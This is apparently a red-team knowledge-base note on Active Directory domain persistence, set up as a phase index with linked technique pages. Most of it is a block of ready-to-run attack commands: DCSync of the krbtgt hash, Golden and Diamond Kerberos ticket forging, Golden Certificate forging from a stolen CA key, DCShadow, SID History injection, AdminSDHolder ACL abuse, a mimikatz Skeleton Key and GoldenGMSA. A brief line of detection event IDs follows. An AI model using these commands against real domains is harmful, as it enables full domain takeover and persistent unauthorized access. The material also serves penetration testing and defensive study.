---
note_id: AD-P6
title: "Domain Persistence & Dominance"
type: phase_moc
impact_tier: moc
canvas_node_id: 3bbbd2950c23
tags: [active-directory, phase-moc]
aliases: ["Domain Persistence & Dominance"]
---

# Domain Persistence & Dominance

---

### Objective
Survive remediation, scoped and reversible.

### Ladder
**krbtgt → Golden/Diamond → Golden Certificate (CA key) → DCShadow/SID History → AdminSDHolder → DSRM → Skeleton Key (memory, temporary) → GoldenGMSA.**

### Exhaustive commands
```bash
# ── DCSync krbtgt ─────────────────────────────────────────────────────
impacket-secretsdump -just-dc-user krbtgt \
  corp.local/svc:'Password123!'@10.10.10.5

# ── Golden Ticket ─────────────────────────────────────────────────────
impacket-ticketer -nthash <krbtgt> -domain-sid S-1-5-21-X \
  -domain corp.local Administrator
export KRB5CCNAME=Administrator.ccache

# ── Diamond Ticket ────────────────────────────────────────────────────
Rubeus.exe diamond /tgtdeleg /ticketuser:administrator \
  /ticketuserid:500 /groups:512

# ── Golden Certificate ───────────────────────────────────────────────
certutil -backupKey C:\backup
ForgeCert.exe --CaCertPath ca.pfx --CaCertPassword p \
  --Subject "CN=Administrator" \
  --SubjectAltName administrator@corp.local --NewCertPath admin.pfx
certipy auth -pfx admin.pfx -dc-ip 10.10.10.5

# ── DCShadow ──────────────────────────────────────────────────────────
lsadump::dcshadow /object:CN=Victim,CN=Users,DC=corp,DC=local \
  /attribute:primaryGroupID /value:512
lsadump::dcshadow /push

# ── SID History ───────────────────────────────────────────────────────
Set-DomainObject -Identity lowpriv -Set @{sidHistory='S-1-5-21-X-500'}

# ── AdminSDHolder ─────────────────────────────────────────────────────
Add-ObjectAcl -TargetADSprefix 'CN=AdminSDHolder,CN=System,DC=corp,DC=local' \
  -PrincipalSamAccountName lowpriv -Rights All
Invoke-SDPropagator -timeoutMinutes 1

# ── Skeleton Key ──────────────────────────────────────────────────────
mimikatz # privilege::debug
mimikatz # misc::skeleton

# ── GoldenGMSA (KDS root key required) ───────────────────────────────
GoldenGMSA.exe kdsinfo
GoldenGMSA.exe compute --sid <SID> --kdskey <base64> --pwdid <base64>
```

### Detection
**4662** replication; **4769 without 4768**; **5136** on AdminSDHolder; **4742/5136** sIDHistory writes; CA key export; LSASS patch telemetry.

---

## Connections
- **Parent MOC:** [[06 - Domain Persistence & Dominance]]
- **Upstream / Prerequisites:** [[05 - Lateral Movement]] *(Stage 5 -> 6)*
- **Downstream / Next Steps:** [[07 - Cross-Forest, Hybrid & Cloud Pivot]] *(Stage 6 -> 7)*

### Techniques in This Phase
- [[Diamond ticket]] (`AD-6-01`) `(Tier-0)`
- [[Golden certificate (CA key theft)]] (`AD-6-02`) `(Tier-0)`
- [[DCShadow]] (`AD-6-03`) `(Tier-0)`
- [[AD CS ESC12 (CA signing-key exposure)]] (`AD-6-04`)
- [[Skeleton key]] (`AD-6-05`) `(Tier-0)`
- [[DCSync]] (`AD-6-06`) `(Tier-0)`
- [[Golden ticket]] (`AD-6-07`) `(Tier-0)`
- [[AdminSDHolder - SDProp persistence]] (`AD-6-08`) `(Tier-0)`
- [[Silver ticket]] (`AD-6-09`) `(Tier-0)`
- [[SID history injection]] (`AD-6-10`) `(Tier-0)`
- **Visual Map:** [[AD.canvas]]
